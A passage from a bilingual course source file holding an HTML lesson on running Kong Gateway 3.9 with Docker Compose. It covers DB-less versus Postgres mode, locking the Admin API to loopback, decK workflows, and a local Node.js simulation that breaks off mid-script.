  <li><strong>Chỉ thêm tầng khi thật sự xứng đáng và kiểm chặt thay đổi dùng chung:</strong> mỗi lớp proxy thêm vào đều tốn độ trễ, RAM; mọi thay đổi hạ tầng/cấu hình dùng chung cần kiểm tự động (thử cả công cụ kiểm), triển khai từng phần và có đường quản trị dự phòng.</li>
</ul>

<a class="link-card" href="https://developer.konghq.com/gateway/" target="_blank" rel="noopener">
  <span class="lc-ico">🦍</span>
  <span class="lc-body"><span class="lc-title">Kong Gateway — Tài liệu chính thức</span><span class="lc-sub">Tài liệu kiến trúc Services, Routes, Upstreams và Plugins của Kong (lưu ý: trang viết cho bản mới tới 3.17; khi chạy kong:3.9 kiểm đúng danh sách plugin OSS).</span></span>
</a>
<a class="link-card" href="https://developer.konghq.com/gateway/db-less-mode/" target="_blank" rel="noopener">
  <span class="lc-ico">📄</span>
  <span class="lc-body"><span class="lc-title">Kong Gateway — Chế độ DB-less và cấu hình khai báo</span><span class="lc-sub">Cách dùng tệp YAML khai báo (_format_version: "3.0") cho upstreams, services, routes và consumers mà không cần cơ sở dữ liệu.</span></span>
</a>
<a class="link-card" href="https://microservices.io/patterns/apigateway.html" target="_blank" rel="noopener">
  <span class="lc-ico">🧭</span>
  <span class="lc-body"><span class="lc-title">Microservices.io — Mẫu kiến trúc API Gateway / BFF</span><span class="lc-sub">Phân tích kinh điển vì sao client bên ngoài đi qua gateway còn giao tiếp nội bộ giữa các service đi theo con đường riêng.</span></span>
</a>
<a class="link-card" href="https://datatracker.ietf.org/doc/html/rfc6585" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">IETF RFC 6585 — Mã trạng thái HTTP 429 Too Many Requests</span><span class="lc-sub">Đặc tả chuẩn định nghĩa mã 429 và header Retry-After mà reverse proxy và API gateway dùng khi giới hạn lượt gọi.</span></span>
</a>
<a class="link-card" href="https://engineering.fb.com/2021/10/05/networking-traffic/outage-details/" target="_blank" rel="noopener">
  <span class="lc-ico">🚨</span>
  <span class="lc-body"><span class="lc-title">Meta Engineering — Hậu kiểm sự cố ngày 04/10/2021</span><span class="lc-sub">Bài phân tích chính thức cho thấy một thay đổi cấu hình tầng mạng không được chặn kịp có thể cô lập cả hệ thống khoẻ mạnh.</span></span>
</a>
</div>
`,
    },
    {
      title: "0.2 — Running Kong locally with Docker Compose|||0.2 — Chạy Kong trên máy bằng Docker Compose",
      slug: "api-gateway-0-2-cai-dat",
      type: "LESSON",
      isFreePreview: true,
      description: "Dựng Kong Gateway 3.9 trên máy bằng Docker Compose: chọn giữa chế độ DB-less và Postgres, hiểu bốn cổng Proxy/Admin API/Kong Manager, khoá cổng 8001 và dùng decK quản lý cấu hình khai báo.",
      content: `
<div class="ml-en">
<span class="eyebrow">Section 0 · Lesson 0.2 · Local Kong Setup with Docker Compose</span>
<h2>One Docker Compose file gives you a real Kong Gateway — as long as you pick the right mode and lock the control room</h2>
<p class="lead">You now know what an API Gateway is and where it sits relative to Nginx, load balancers and service meshes. In this lesson you will stand up a real local <strong>Kong Gateway</strong> environment using Docker Compose, decide between <strong>DB-less</strong> and <strong>Postgres</strong> mode, understand every default port (Proxy, Admin API, Kong Manager), see why an exposed port <code>8001</code> hands your entire backend to attackers, and learn how <strong>decK</strong> turns gateway configuration into reviewable Git code. Along the way, you will run two real Node.js simulations that prove every control-plane behavior live on <code>127.0.0.1</code>.</p>

<h3>Inside one Kong container: four ports, two planes, and the kong:3.9 version note</h3>
<p>Return to our office-tower analogy from <a href="/courses/api-gateway/learn?lessonSlug=api-gateway-0-8-bat-dau-tai-day">Start here (1/2)</a>. When you start a single Kong container, you are not just opening one lobby door — you are opening <strong>two completely separate planes</strong> inside the same process:</p>

<div class="kv-grid">
  <div class="kv"><span class="k">🚪 Proxy — ports 8000 (HTTP) &amp; 8443 (HTTPS)</span><span class="v">The public lobby doorway (<strong>Data Plane</strong>). Listens on all interfaces by default and forwards client API requests to your backend services (Node.js, Spring Boot).</span></div>
  <div class="kv"><span class="k">🎛️ Admin API — ports 8001 (HTTP) &amp; 8444 (HTTPS)</span><span class="v">The locked control room behind the desk (<strong>Control Plane</strong>). A REST API that inspects health and rewrites routes, upstreams, keys and plugins — bound to <code>127.0.0.1</code> by default so outsiders cannot touch it.</span></div>
  <div class="kv"><span class="k">🖥️ Kong Manager — port 8002</span><span class="v">The wall-mounted touchscreen wired to the control room. An official web UI that talks to the Admin API so you can visually browse services, routes and plugins in your browser.</span></div>
  <div class="kv"><span class="k">⚙️ KONG_* environment rule</span><span class="v">Every Kong configuration setting can be set via an environment variable prefixed with <code>KONG_</code> in uppercase — for example <code>declarative_config</code> becomes <code>KONG_DECLARATIVE_CONFIG</code>.</span></div>
</div>

<div class="lz-stack">
  <div class="lz-layer"><span class="lz-k">Data Plane (:8000 / :8443)</span><span class="lz-v">Public Proxy — accepts browser, mobile and partner API traffic, runs plugins (auth, rate limit, cache), forwards to upstreams.</span></div>
  <div class="lz-layer"><span class="lz-k">Control Plane (:8001 / :8444)</span><span class="lz-v">Admin API — private REST endpoint for inspecting <code>/status</code>, listing routes, reloading declarative config (<code>POST /config</code>) or editing entities in DB mode.</span></div>
  <div class="lz-layer"><span class="lz-k">Web UI (:8002)</span><span class="lz-v">Kong Manager — browser dashboard backed by the Admin API. Read-only in OSS DB-less mode; interactive in Postgres mode.</span></div>
  <div class="lz-layer"><span class="lz-k">Config Store (RAM or Postgres)</span><span class="lz-v">Either an in-memory snapshot loaded from <code>kong.yml</code> (<code>KONG_DATABASE=off</code>) OR persistent tables inside PostgreSQL (<code>KONG_DATABASE=postgres</code>).</span></div>
</div>

<div class="callout warn"><p><strong>Version &amp; edition note before you pull Docker images:</strong> This course uses the official open-source Docker image <strong><code>kong:3.9</code></strong> (published on Docker Hub under Apache-2.0; Alpine images and CentOS packages were dropped starting in Kong 3.4, so do <em>not</em> look for a <code>kong:3.9-alpine</code> tag). Note that <code>developer.konghq.com</code> documents newer commercial Kong Gateway releases (up to 3.17 as of December 2026), so online docs may mention commercial-only features — such as Admin API RBAC, <code>openid-connect</code>, <code>rate-limiting-advanced</code>, or the <code>canary</code> plugin — that are not included in open-source <code>kong:3.9</code>.</p></div>

<div class="callout ok"><p>↪ Already covered in <a href="/courses/docker/learn?lessonSlug=dk-9-1-file-dau-tien">Docker 9.1 (Your first Compose file)</a>, <a href="/courses/docker/learn?lessonSlug=dk-9-3-thu-tu-khoi-dong">Docker 9.3 (depends_on, healthcheck &amp; startup order)</a>, <a href="/courses/docker/learn?lessonSlug=dk-8-2-cong-bo-cong">Docker 8.2 (Publishing ports &amp; the firewall trap)</a> and <a href="/courses/docker/learn?lessonSlug=dk-8-4-toi-may-chu">Docker 8.4 (localhost, host machine &amp; container networking)</a>: how Docker Compose defines services, networks, volumes and healthchecks. We will not re-teach Compose basics here — instead, we focus strictly on how Kong runs inside Compose, how its two modes differ, and how to wire its ports safely.</p></div>

<h3>DB-less vs Postgres: printed rulebook on the desk vs ledger in the vault</h3>
<p>The first architectural decision you make when running Kong is <strong>where Kong stores its configuration</strong> (Services, Routes, Upstreams, Consumers, Plugins). Kong gives you two classic modes for local development and single-cluster deployments:</p>
<ul>
  <li><strong>DB-less mode (<code>KONG_DATABASE=off</code>):</strong> Think of a <strong>laminated rulebook printed every morning and placed on the reception desk</strong>. You write all services, routes and plugins in one declarative YAML file (<code>kong.yml</code> starting with <code>_format_version: "3.0"</code>) and point Kong to it with <code>KONG_DECLARATIVE_CONFIG</code>. Kong loads the entire file into RAM. There is no PostgreSQL container to start, migrate or back up. During operation, the Admin API is <strong>read-only</strong> (<code>GET /status</code>, <code>GET /services</code>, <code>GET /routes</code> work; incremental <code>POST /routes</code> is rejected), except for one special endpoint: <code>POST /config</code>, which validates and swaps the entire in-memory config atomically.</li>
  <li><strong>Postgres mode (<code>KONG_DATABASE=postgres</code>):</strong> Think of a <strong>shared ledger locked inside the building&#39;s accounting vault</strong>. You run a PostgreSQL container alongside Kong, initialize Kong&#39;s schema once with <code>kong migrations bootstrap</code>, and then start Kong. Now the Admin API accepts live incremental CRUD calls (<code>POST /services</code>, <code>POST /routes</code>, <code>PATCH</code>, <code>DELETE</code>), Kong Manager can create and edit entities directly in the browser, and every change persists across container restarts.</li>
</ul>

<div class="lz-flow">
  <div class="lz-step"><span class="lz-k">DB-less boot</span><span class="lz-t">Read kong.yml into RAM</span><span class="lz-d"><code>KONG_DATABASE=off</code> starts in seconds with 1 container; Admin API is read-only except full-file <code>POST /config</code>.</span></div>
  <div class="lz-step"><span class="lz-k">Postgres boot 1</span><span class="lz-t">Start Postgres + healthcheck</span><span class="lz-d">Compose starts PostgreSQL and waits until <code>pg_isready</code> succeeds before touching Kong.</span></div>
  <div class="lz-step"><span class="lz-k">Postgres boot 2</span><span class="lz-t">Run kong migrations bootstrap</span><span class="lz-d">One-shot container creates Kong&#39;s internal tables (services, routes, plugins) and exits with code 0.</span></div>
  <div class="lz-step"><span class="lz-k">Postgres boot 3</span><span class="lz-t">Start Kong + live CRUD</span><span class="lz-d">Kong connects to Postgres; Admin API and Kong Manager can add/edit entities live and survive restarts.</span></div>
</div>

<table>
  <thead>
    <tr><th>Dimension</th><th>DB-less mode (<code>KONG_DATABASE=off</code>)</th><th>Postgres mode (<code>KONG_DATABASE=postgres</code>)</th></tr>
  </thead>
  <tbody>
    <tr><td><strong>Containers needed locally</strong></td><td>1 (<code>kong:3.9</code> only)</td><td>3 steps (<code>postgres</code> + one-shot <code>kong-migrations</code> + <code>kong:3.9</code>)</td></tr>
    <tr><td><strong>Source of truth</strong></td><td>Declarative YAML file (<code>kong.yml</code>) in Git</td><td>PostgreSQL database tables</td></tr>
    <tr><td><strong>Admin API writes</strong></td><td>Read-only (<code>405</code> on <code>POST /routes</code>); full atomic reload via <code>POST /config</code></td><td>Full live CRUD (<code>POST</code>, <code>PATCH</code>, <code>DELETE</code> per entity)</td></tr>
    <tr><td><strong>Kong Manager (:8002)</strong></td><td>Read-only visual inspector</td><td>Interactive create/edit UI (risk of untracked ClickOps drift)</td></tr>
    <tr><td><strong>RAM &amp; failure surface</strong></td><td>Lighter RAM; no DB outage can block Kong startup</td><td>Needs extra RAM for Postgres; DB migration/outage affects control plane</td></tr>
    <tr><td><strong>Plugin limits to know</strong></td><td>Cannot use DB-backed features like <code>rate-limiting</code> with <code>policy: cluster</code> (use <code>policy: local</code> or <code>policy: redis</code> instead)</td><td>Supports DB-backed state such as <code>policy: cluster</code> and DB-stored OAuth2 tokens</td></tr>
    <tr><td><strong>Best fit</strong></td><td>Default for this course, GitOps pipelines, Kubernetes, lightweight VPS/laptops</td><td>Teams needing dynamic per-entity API writes, Control Plane in Hybrid deployments, or DB-backed plugins</td></tr>
  </tbody>
</table>

<p><strong>What if? Two situations that catch beginners on day one:</strong></p>
<ol>
  <li><strong>What if you reload a DB-less Kong via <code>POST /config</code> and then restart the container?</strong> Because DB-less stores the reloaded config only in RAM, restarting the container reloads whatever is inside the mounted <code>kong.yml</code> file on disk — any unsaved <code>POST /config</code> change vanishes. That is a feature, not a bug: it forces Git to stay the single source of truth.</li>
  <li><strong>What if you start Kong in Postgres mode without running <code>kong migrations bootstrap</code> first?</strong> Kong refuses to boot because its internal tables do not exist yet. Worse, if you run <code>kong migrations bootstrap</code> blindly without waiting for Postgres&#39;s healthcheck, the migration container crashes during cold boot while Postgres is still initializing.</li>
</ol>

<div class="note-ct"><p><strong>Real-world context — cuongthai.com&#39;s 6 GB VPS:</strong> cuongthai.com runs its entire stack (Next.js, Express, PostgreSQL, Redis) inside Docker Compose on a single <strong>6 GB RAM VPS</strong>, where extra memory pressure previously triggered OS out-of-memory kills (<code>Exited (137)</code>). When you add a gateway to a modest VPS or student laptop, running Kong in <strong>DB-less mode</strong> avoids spawning a second PostgreSQL instance just for routing rules.</p></div>

<div class="pitfall co-tieu-de"><p><strong>Trap — writing <code>url: http://localhost:3001</code> inside <code>kong.yml</code> and wondering why Kong returns <code>502 Bad Gateway</code>.</strong> Inside a Docker container, <code>localhost</code> means <em>the Kong container itself</em>, not your Mac/Windows laptop where your Express or Spring Boot app is listening. If your backend runs inside the same Docker Compose file, use its Compose service name (e.g., <code>http://rooms-service:3001</code>). If your backend runs directly on your host machine while Kong runs in Docker, target <code>http://host.docker.internal:3001</code> (and add <code>extra_hosts: ["host.docker.internal:host-gateway"]</code> in Compose so Linux works identically to macOS/Windows).</p></div>

<h3>Admin API and Kong Manager: power tools — and the security trap of port 8001</h3>
<p>When you open Kong&#39;s ports in Docker Compose, one subtle networking detail trips up almost every developer moving from local tests to a VPS:</p>
<ul>
  <li>Inside the container, Kong binds Admin API to <code>127.0.0.1:8001</code> by default. If you leave it at <code>127.0.0.1</code> inside the container, Docker port forwarding from your laptop cannot reach it!</li>
  <li>So in Compose you set <code>KONG_ADMIN_LISTEN=0.0.0.0:8001</code> <em>inside the container</em>, and then lock the host-side mapping to <strong><code>"127.0.0.1:8001:8001"</code></strong> (and <strong><code>"127.0.0.1:8002:8002"</code></strong> for Kong Manager). Now your own laptop can call <code>http://127.0.0.1:8001/status</code> and browse <code>http://localhost:8002</code>, while no external machine on Wi-Fi or the public Internet can touch port 8001.</li>
</ul>

<p><strong>Attacker perspective — what happens if you forget <code>127.0.0.1:</code> and write <code>"8001:8001"</code> on a VPS?</strong> Remember from <a href="/courses/docker/learn?lessonSlug=dk-8-2-cong-bo-cong">Docker 8.2</a> that Docker publishes <code>8001:8001</code> on <code>0.0.0.0</code> and writes iptables rules that bypass basic host firewalls like UFW. Worse yet, <strong>open-source <code>kong:3.9</code> has NO built-in authentication or RBAC on the Admin API</strong> (Admin RBAC belongs to the commercial edition; hardening Kong OSS in production is covered in <a href="/courses/api-gateway/learn?lessonSlug=api-gateway-8-3-bao-mat-admin">Lesson 8.3</a>). That turns an exposed port <code>8001</code> into an unlocked master switchboard on the public Internet — a textbook <em>Security Misconfiguration</em> and gateway-level <em>SSRF</em> risk listed in the <strong>OWASP API Security Top 10 (2023)</strong>:</p>

<div class="lz-flow">
  <div class="lz-step"><span class="lz-k">1. Scan</span><span class="lz-t">Bot finds open :8001</span><span class="lz-d">Automated scanners probe cloud VPS IP ranges for <code>GET :8001/status</code> and confirm an unprotected Kong Admin API.</span></div>
  <div class="lz-step"><span class="lz-k">2. Disarm</span><span class="lz-t">Delete auth &amp; rate plugins</span><span class="lz-d">One <code>DELETE</code> call removes <code>key-auth</code> or <code>jwt</code>; or <code>GET /key-auths</code> dumps every customer API key in cleartext.</span></div>
  <div class="lz-step"><span class="lz-k">3. Hijack / SSRF</span><span class="lz-t">Inject rogue route</span><span class="lz-d">Attacker adds a route pointing to internal cloud metadata or an attacker server, turning your gateway into an internal proxy and credential thief.</span></div>
  <div class="lz-step"><span class="lz-k">4. Defense</span><span class="lz-t">Bind loopback + DB-less</span><span class="lz-d">Always publish <code>127.0.0.1:8001:8001</code>, use DB-less mode (no incremental writes), and keep Admin API behind VPN/private network in prod.</span></div>
</div>

<p>Even without an outside hacker, unchecked control-plane changes can take down an entire platform. In <strong>Meta&#39;s October 4, 2021 outage</strong> (documented in Meta Engineering&#39;s official postmortem), a routine maintenance configuration command cut backbone network connections and a bug in the audit tool failed to stop it, causing DNS servers to withdraw BGP routes worldwide. On a smaller scale, on <strong>02/07/2026</strong>, <code>cuongthai.com</code> shipped a stale build missing the <code>/api/v1/gifs</code> route (returning <code>404</code>), leading the team to add an automated post-deploy smoke test checking every core route. Both incidents teach the exact same gateway rule: <strong>never mutate live routing rules casually by hand, and always verify routes right after every reload.</strong></p>

<div class="pitfall co-tieu-de"><p><strong>Trap — treating Kong Manager (<code>:8002</code>) as your production deployment tool ("ClickOps").</strong> Kong Manager is wonderful on your laptop for visualizing how Services, Routes and Plugins connect. However, if engineers click edits directly in Kong Manager on staging or production, those changes bypass Git history and peer review. Two weeks later nobody remembers why a timeout was changed, and the next automated deploy silently overwrites that manual fix.</p></div>

<h3>decK: turning Kong configuration into reviewable Git code</h3>
<p>If clicking in Kong Manager creates configuration drift and calling <code>curl -X POST :8001/routes</code> one by one is hard to repeat across dev, staging and production, how do real engineering teams manage Kong? They use <strong>decK</strong> — Kong&#39;s official declarative configuration CLI.</p>
<p>Picture a construction inspector carrying the approved blueprint from Git (<code>kong.yml</code>). Before moving a single brick, the inspector checks the blueprint for typos (<code>validate</code>), walks through the live lobby to list every difference between the blueprint and reality (<code>diff</code>), and finally brings the lobby into exact alignment with the blueprint (<code>sync</code>):</p>

<div class="lz-map">
  <div class="lz-node"><span class="lz-badge">1</span><div class="lz-nbody"><div class="lz-ntitle">Edit <code>kong.yml</code> in a Git branch</div><div class="lz-nsub">Declare Services, Routes, Consumers and Plugins in plain YAML (<code>_format_version: "3.0"</code>) so every change has an author, commit message and diff.</div></div></div>
  <div class="lz-node"><span class="lz-badge">2</span><div class="lz-nbody"><div class="lz-ntitle"><code>deck file validate kong.yml</code></div><div class="lz-nsub">Offline syntax and schema validation in seconds — catches missing fields or invalid paths before touching any running gateway.</div></div></div>
  <div class="lz-node"><span class="lz-badge">3</span><div class="lz-nbody"><div class="lz-ntitle"><code>deck gateway diff kong.yml --kong-addr http://127.0.0.1:8001</code></div><div class="lz-nsub">Dry-run comparison against live Kong Admin API: prints exact <code>creating</code>, <code>updating</code> and <code>deleting</code> lines — immediately exposing any manual ClickOps drift.</div></div></div>
  <div class="lz-node"><span class="lz-badge">4</span><div class="lz-nbody"><div class="lz-ntitle"><code>deck gateway sync kong.yml --kong-addr http://127.0.0.1:8001</code></div><div class="lz-nsub">Applies the exact desired state to Kong (works with Postgres mode and can also push declarative state cleanly in CI/CD). Use <code>deck gateway dump</code> when you need to export an existing Postgres Kong into YAML first.</div></div></div>
  <div class="lz-node"><span class="lz-badge">5</span><div class="lz-nbody"><div class="lz-ntitle">Post-sync smoke test</div><div class="lz-nsub">Hit key routes through proxy port <code>8000</code> and assert expected HTTP status codes (<code>200</code>/<code>401</code>, never surprise <code>404</code>/<code>502</code>).</div></div></div>
</div>

<p>We keep this lesson focused on understanding what <code>decK</code> does and running its core commands; splitting large configs across teams, GitHub Actions automation and full GitOps review pipelines are covered in depth in <a href="/courses/api-gateway/learn?lessonSlug=api-gateway-1-3-khai-bao">Lesson 1.3 (Declarative config &amp; GitOps)</a>.</p>

<h3>Run it step by step: live Node.js gateway simulations — plus your ready-to-run Kong 3.9 Docker Compose files</h3>
<p>We keep our two learning layers completely distinct: first, <strong>two self-contained Node.js 22+ scripts actually executed on the authoring machine (macOS arm64, Node v22.23.3)</strong> with verified live outputs; second, the <strong>complete Kong OSS <code>kong:3.9</code> Docker Compose and <code>kong.yml</code> files</strong> for you to run locally with Docker (not executed on the authoring machine because Docker and Kong are not installed here, so no fake terminal output is attached).</p>

<p><strong>Demo 1 — DB-less vs Postgres Admin API behavior live on <code>127.0.0.1</code>:</strong> Save <code>chay/api-gateway-0-2-cai-dat/01-dbless-vs-db-admin-api.mjs</code> and run it with Node 22+. Watch Part A prove that DB-less blocks incremental <code>POST /routes</code> with <code>405</code>, accepts full-file atomic reload via <code>POST /config</code>, and keeps existing routes alive when a broken config is rejected with <code>400</code>. Then watch Part B prove that Postgres mode allows incremental <code>POST /services</code> + <code>POST /routes</code> and survives a full gateway container restart:</p>

<pre><code class="language-javascript"><span class="tok-comment">// chay/api-gateway-0-2-cai-dat/01-dbless-vs-db-admin-api.mjs</span>
<span class="tok-comment">// Run with Node 22+: node chay/api-gateway-0-2-cai-dat/01-dbless-vs-db-admin-api.mjs</span>
import http from 'node:http';

const PORT_ROOMS = 21435;
const PORT_BOOKINGS = 21436;
const PORT_DBLESS_PROXY = 21437;
const PORT_DBLESS_ADMIN = 21438;
const PORT_DB_PROXY = 21439;
const PORT_DB_ADMIN = 21440;

const readJsonBody = (req) =&gt;
  new Promise((resolve, reject) =&gt; {
    const chunks = [];
    req.on('data', (chunk) =&gt; chunks.push(chunk));
    req.on('end', () =&gt; {
      try {
        const raw = Buffer.concat(chunks).toString('utf8');
        resolve(raw ? JSON.parse(raw) : {});
      } catch (err) {
        reject(err);
      }
    });
    req.on('error', reject);
  });

const listen = (server, port) =&gt;
  new Promise((resolve, reject) =&gt; {
    server.once('error', reject);
    server.listen(port, '127.0.0.1', () =&gt; resolve());
  });

const close = (server) =&gt;
  new Promise((resolve) =&gt; server.close(() =&gt; resolve()));

<span class="tok-comment">// Upstream 1: LabFlow Rooms Service (Node.js)</span>
const roomsService = http.createServer((req, res) =&gt; {
  res.writeHead(200, { 'Content-Type': 'application/json' });
  res.end(
    JSON.stringify({
      service: 'rooms-service',
      path: req.url,
      rooms: ['Lab-A101', 'Lab-B204'],
    }),
  );
});

<span class="tok-comment">// Upstream 2: LabFlow Bookings Service (Spring Boot simulator)</span>
const bookingsService = http.createServer((req, res) =&gt; {
  res.writeHead(200, { 'Content-Type': 'application/json' });
  res.end(
    JSON.stringify({
      service: 'bookings-service',
      path: req.url,
      bookingsToday: 3,
    }),
  );
});

<span class="tok-comment">// Helper: build a mini gateway pair (Proxy + Admin API)</span>
function createMiniKong({ mode, store }) {
  const proxyServer = http.createServer(async (req, res) =&gt; {
    const urlPath = req.url ?? '/';
    const route = store.routes.find((r) =&gt; urlPath.startsWith(r.pathPrefix));
    if (!route) {
      res.writeHead(404, { 'Content-Type': 'application/json' });
      res.end(JSON.stringify({ message: 'no Route matched with those values' }));
      return;
    }
    const svc = store.services.find((s) =&gt; s.name === route.service);
    if (!svc) {
      res.writeHead(502, { 'Content-Type': 'application/json' });
      res.end(JSON.stringify({ message: 'upstream service missing' }));
      return;
    }
    const forwardPath = route.stripPath
      ? urlPath.slice(route.pathPrefix.length) || '/'
      : urlPath;
    const upstream = await fetch(&#96;&#36;{svc.url}&#36;{forwardPath}&#96;);
    const body = await upstream.text();
    res.writeHead(upstream.status, {
      'Content-Type': 'application/json',
      'X-Kong-Mode': mode,
      'X-Matched-Route': route.name,
    });
    res.end(body);
  });

  const adminServer = http.createServer(async (req, res) =&gt; {
    const method = req.method ?? 'GET';
    const urlPath = req.url ?? '/';

    if (method === 'GET' &amp;&amp; urlPath === '/status') {
      res.writeHead(200, { 'Content-Type': 'application/json' });
      res.end(
        JSON.stringify({
          mode,
          database: mode === 'db-less' ? 'off' : 'postgres-sim',
          services: store.services.length,
          routes: store.routes.length,
        }),
      );
      return;
    }

    if (method === 'GET' &amp;&amp; urlPath === '/routes') {
      res.writeHead(200, { 'Content-Type': 'application/json' });
      res.end(JSON.stringify({ data: store.routes }));
      return;
    }

    <span class="tok-comment">// DB-less mode: POST /config replaces the entire snapshot atomically</span>
    if (method === 'POST' &amp;&amp; urlPath === '/config') {
      if (mode !== 'db-less') {
        res.writeHead(400, { 'Content-Type': 'application/json' });
        res.end(JSON.stringify({ message: '/config is only for DB-less mode' }));
        return;
      }
      const next = await readJsonBody(req);
      const serviceNames = new Set((next.services ?? []).map((s) =&gt; s.name));
      const invalidRoute = (next.routes ?? []).find(
        (r) =&gt; !serviceNames.has(r.service),
      );
      if (invalidRoute) {
        res.writeHead(400, { 'Content-Type': 'application/json' });
        res.end(
          JSON.stringify({
            error: &#96;declarative validation failed: route "&#36;{invalidRoute.name}" references unknown service "&#36;{invalidRoute.service}"&#96;,
          }),
        );
        return;
      }
      store.services = next.services;
      store.routes = next.routes;
      res.writeHead(201, { 'Content-Type': 'application/json' });
      res.end(
        JSON.stringify({
          reloaded: true,
          services: store.services.length,
          routes: store.routes.length,
        }),
      );
      return;
    }

    <span class="tok-comment">// Incremental CRUD endpoints: blocked in DB-less, allowed in DB mode</span>
    if (method === 'POST' &amp;&amp; urlPath === '/services') {
      if (mode === 'db-less') {
        res.writeHead(405, { 'Content-Type': 'application/json' });
        res.end(
          JSON.stringify({
            message: 'cannot create services in DB-less mode (Admin API is read-only; use POST /config)',
          }),
        );
        return;
      }
      const svc = await readJsonBody(req);
      store.services.push(svc);
      res.writeHead(201, { 'Content-Type': 'application/json' });
      res.end(JSON.stringify({ created: svc.name }));
      return;
    }

    if (method === 'POST' &amp;&amp; urlPath === '/routes') {
      if (mode === 'db-less') {
        res.writeHead(405, { 'Content-Type': 'application/json' });
        res.end(
          JSON.stringify({
            message: 'cannot create routes in DB-less mode (Admin API is read-only; use POST /config)',
          }),
        );
        return;
      }
      const route = await readJsonBody(req);
      store.routes.push(route);
      res.writeHead(201, { 'Content-Type': 'application/json' });
      res.end(JSON.stringify({ created: route.name }));
      return;
    }

    res.writeHead(404, { 'Content-Type': 'application/json' });
    res.end(JSON.stringify({ message: 'admin endpoint not found' }));
  });

  return { proxyServer, adminServer };
}

const safetyTimer = setTimeout(() =&gt; {
  console.error('Safety timeout reached — forcing exit');
  process.exit(1);
}, 15000);
safetyTimer.unref();

const dblessStore = {
  services: [{ name: 'rooms-svc', url: &#96;http://127.0.0.1:&#36;{PORT_ROOMS}&#96; }],
  routes: [
    { name: 'rooms-route', service: 'rooms-svc', pathPrefix: '/api/rooms', stripPath: true },
  ],
};
const dblessKong = createMiniKong({ mode: 'db-less', store: dblessStore });

<span class="tok-comment">// External store simulating PostgreSQL persisting across gateway restarts</span>
const externalPostgresStore = { services: [], routes: [] };
let dbKong = createMiniKong({ mode: 'postgres', store: externalPostgresStore });

try {
  await Promise.all([
    listen(roomsService, PORT_ROOMS),
    listen(bookingsService, PORT_BOOKINGS),
    listen(dblessKong.proxyServer, PORT_DBLESS_PROXY),
    listen(dblessKong.adminServer, PORT_DBLESS_ADMIN),
    listen(dbKong.proxyServer, PORT_DB_PROXY),
    listen(dbKong.adminServer, PORT_DB_ADMIN),
  ]);

  console.log('=== PART A: DB-LESS MODE (KONG_DATABASE=off) ===');

  const a1 = await fetch(&#96;http://127.0.0.1:&#36;{PORT_DBLESS_PROXY}/api/rooms/list&#96;);
  console.log(&#96;1. Proxy GET /api/rooms/list -&gt; HTTP &#36;{a1.status} [mode=&#36;{a1.headers.get('x-kong-mode')}] &#36;{await a1.text()}&#96;);

  const a2 = await fetch(&#96;http://127.0.0.1:&#36;{PORT_DBLESS_PROXY}/api/bookings/today&#96;);
  console.log(&#96;2. Proxy GET /api/bookings/today (before reload) -&gt; HTTP &#36;{a2.status} &#36;{await a2.text()}&#96;);

  const a3 = await fetch(&#96;http://127.0.0.1:&#36;{PORT_DBLESS_ADMIN}/status&#96;);
  console.log(&#96;3. Admin GET /status -&gt; HTTP &#36;{a3.status} &#36;{await a3.text()}&#96;);

  const a4 = await fetch(&#96;http://127.0.0.1:&#36;{PORT_DBLESS_ADMIN}/routes&#96;, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ name: 'bookings-route', service: 'bookings-svc', pathPrefix: '/api/bookings', stripPath: true }),
  });
  console.log(&#96;4. Admin POST /routes (incremental write) -&gt; HTTP &#36;{a4.status} &#36;{await a4.text()}&#96;);

  const a5 = await fetch(&#96;http://127.0.0.1:&#36;{PORT_DBLESS_ADMIN}/config&#96;, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({
      services: [
        { name: 'rooms-svc', url: &#96;http://127.0.0.1:&#36;{PORT_ROOMS}&#96; },
        { name: 'bookings-svc', url: &#96;http://127.0.0.1:&#36;{PORT_BOOKINGS}&#96; },
      ],
      routes: [
        { name: 'rooms-route', service: 'rooms-svc', pathPrefix: '/api/rooms', stripPath: true },
        { name: 'bookings-route', service: 'bookings-svc', pathPrefix: '/api/bookings', stripPath: true },
      ],
    }),
  });
  console.log(&#96;5. Admin POST /config (full declarative reload) -&gt; HTTP &#36;{a5.status} &#36;{await a5.text()}&#96;);

  const a6 = await fetch(&#96;http://127.0.0.1:&#36;{PORT_DBLESS_PROXY}/api/bookings/today&#96;);
  console.log(&#96;6. Proxy GET /api/bookings/today (after reload) -&gt; HTTP &#36;{a6.status} &#36;{await a6.text()}&#96;);

  const a7 = await fetch(&#96;http://127.0.0.1:&#36;{PORT_DBLESS_ADMIN}/config&#96;, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({
      services: [{ name: 'rooms-svc', url: &#96;http://127.0.0.1:&#36;{PORT_ROOMS}&#96; }],
      routes: [{ name: 'broken-route', service: 'ghost-svc', pathPrefix: '/api/ghost', stripPath: true }],
    }),
  });
  const a7After = await fetch(&#96;http://127.0.0.1:&#36;{PORT_DBLESS_PROXY}/api/bookings/today&#96;);
  console.log(&#96;7. Admin POST /config (broken YAML) -&gt; HTTP &#36;{a7.status} &#36;{await a7.text()}&#96;);
  console.log(&#96;   Existing route still alive after rejected config -&gt; HTTP &#36;{a7After.status}&#96;);

  console.log('');
  console.log('=== PART B: POSTGRES MODE (KONG_DATABASE=postgres) ===');

  const b1 = await fetch(&#96;http://127.0.0.1:&#36;{PORT_DB_ADMIN}/services&#96;, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ name: 'bookings-svc', url: &#96;http://127.0.0.1:&#36;{PORT_BOOKINGS}&#96; }),
  });
  const b2 = await fetch(&#96;http://127.0.0.1:&#36;{PORT_DB_ADMIN}/routes&#96;, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ name: 'bookings-route', service: 'bookings-svc', pathPrefix: '/api/bookings', stripPath: true }),
  });
  console.log(&#96;8. Admin POST /services + /routes -&gt; HTTP &#36;{b1.status} / &#36;{b2.status}&#96;);

  <span class="tok-comment">// Simulate restarting the Kong container while Postgres persists</span>
  await Promise.all([close(dbKong.proxyServer), close(dbKong.adminServer)]);
  dbKong = createMiniKong({ mode: 'postgres', store: externalPostgresStore });
  await Promise.all([
    listen(dbKong.proxyServer, PORT_DB_PROXY),
    listen(dbKong.adminServer, PORT_DB_ADMIN),
  ]);

